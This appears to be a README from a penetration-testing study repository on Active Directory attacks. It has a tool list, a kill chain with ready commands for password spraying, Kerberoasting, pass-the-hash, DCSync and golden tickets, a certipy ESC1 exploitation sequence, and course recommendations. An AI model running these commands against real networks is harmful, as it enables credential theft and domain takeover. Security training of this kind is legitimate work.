# 07 - Active Directory Attacks

The most critical skill for real-world engagements. 80%+ of corporate environments run AD.

## Subcategories

```
07-active-directory/
├── enumeration/         # BloodHound, PowerView, ldapsearch
├── kerberos/            # Kerberoasting, AS-REP, tickets
├── adcs/                # Certificate Services exploitation (ESC1-16)
├── lateral-movement/    # PtH, PtT, over-pass-the-hash
├── domain-escalation/   # DCSync, Golden/Silver tickets
├── trust-abuse/         # Forest/domain trust attacks
└── scripts/             # Custom AD attack scripts
```

## Key Tools (Priority Order)

### Tier 1 - Core AD Arsenal
| Tool | Purpose | Time to Learn |
|------|---------|--------------|
| **BloodHound + SharpHound** | AD attack path visualization & collection | 1 week |
| **Impacket suite** | Python AD protocol tools (secretsdump, psexec, etc.) | 1 week |
| **NetExec (nxc)** | Credential validation, spraying, enum at scale | 4 hours |
| **Responder** | LLMNR/NBT-NS poisoning, hash capture | 3 hours |
| **Rubeus** | Kerberos ticket manipulation | 4 hours |
| **Certipy** | ADCS enumeration and exploitation | 4 hours |
| **Mimikatz** | Credential dumping, ticket forging | 4 hours |
| **Evil-WinRM** | WinRM shell for exploitation | 1 hour |

### Tier 2
| Tool | Purpose | Time to Learn |
|------|---------|--------------|
| **PowerView** | PowerShell AD enumeration | 3 hours |
| **ADSearch** | C# LDAP query tool | 2 hours |
| **Kerbrute** | Kerberos user enum + password spraying | 1 hour |
| **ntlmrelayx (Impacket)** | NTLM relay attacks | 3 hours |
| **PetitPotam** | NTLM coercion via MS-EFSRPC | 2 hours |
| **Coercer** | Multiple coercion methods | 2 hours |

## AD Attack Kill Chain

```
1. ENUMERATE
   └─ BloodHound collection (SharpHound)
   └─ NetExec: nxc smb SUBNET --gen-relay-list targets.txt
   └─ ldapsearch / PowerView for detailed queries

2. HARVEST CREDENTIALS
   └─ Responder (LLMNR/NBT-NS poisoning)
   └─ ntlmrelayx (relay captured hashes)
   └─ Kerbrute (user enum + spray)

3. INITIAL DOMAIN ACCESS
   └─ Password spraying: nxc smb DC -u users.txt -p 'Password1'
   └─ AS-REP Roasting: impacket-GetNPUsers DOMAIN/ -usersfile users.txt
   └─ Kerberoasting: impacket-GetUserSPNs DOMAIN/user:pass

4. ESCALATE
   └─ BloodHound: find shortest path to Domain Admin
   └─ ADCS: certipy find -u user@domain -p pass -dc-ip DC_IP
   └─ ACL abuse: GenericAll, WriteDACL, ForceChangePassword

5. LATERAL MOVEMENT
   └─ Pass-the-Hash: nxc smb TARGET -u admin -H HASH
   └─ PsExec: impacket-psexec DOMAIN/admin@TARGET -hashes :HASH
   └─ WinRM: evil-winrm -i TARGET -u admin -H HASH

6. DOMAIN DOMINANCE
   └─ DCSync: impacket-secretsdump DOMAIN/admin@DC -just-dc
   └─ Golden Ticket: ticketer.py -domain DOMAIN -dc-ip DC -nthash KRBTGT_HASH
   └─ Shadow Credentials, DPAPI, etc.
```

## ADCS Exploitation (Trending - ESC1 Most Common)

```bash
# Enumerate ADCS
certipy find -u user@domain -p 'password' -dc-ip DC_IP

# Exploit ESC1 (vulnerable template with SAN)
certipy req -u user@domain -p 'password' -ca CA-NAME -template VULN_TEMPLATE -upn administrator@domain

# Authenticate with certificate
certipy auth -pfx administrator.pfx -dc-ip DC_IP
```

## Practice

- **CRTP (Altered Security)** — Best structured AD course ($249)
- **TCM: Practical AD** — Beginner-friendly intro
- **HTB Academy: Active Directory Enumeration & Attacks** module
- **HTB Pro Labs: Offshore, RastaLabs** — Multi-machine AD environments
- **TryHackMe: "Attacktive Directory"**, "Post-Exploitation Basics"
- Build your own AD lab: 1 DC + 2 workstations in VirtualBox

## Time Investment

~6-8 weeks for solid AD attack methodology. This is where certifications like CRTP and CPTS pay off the most. Worth every hour invested — AD attacks are the bread and butter of real pentesting.
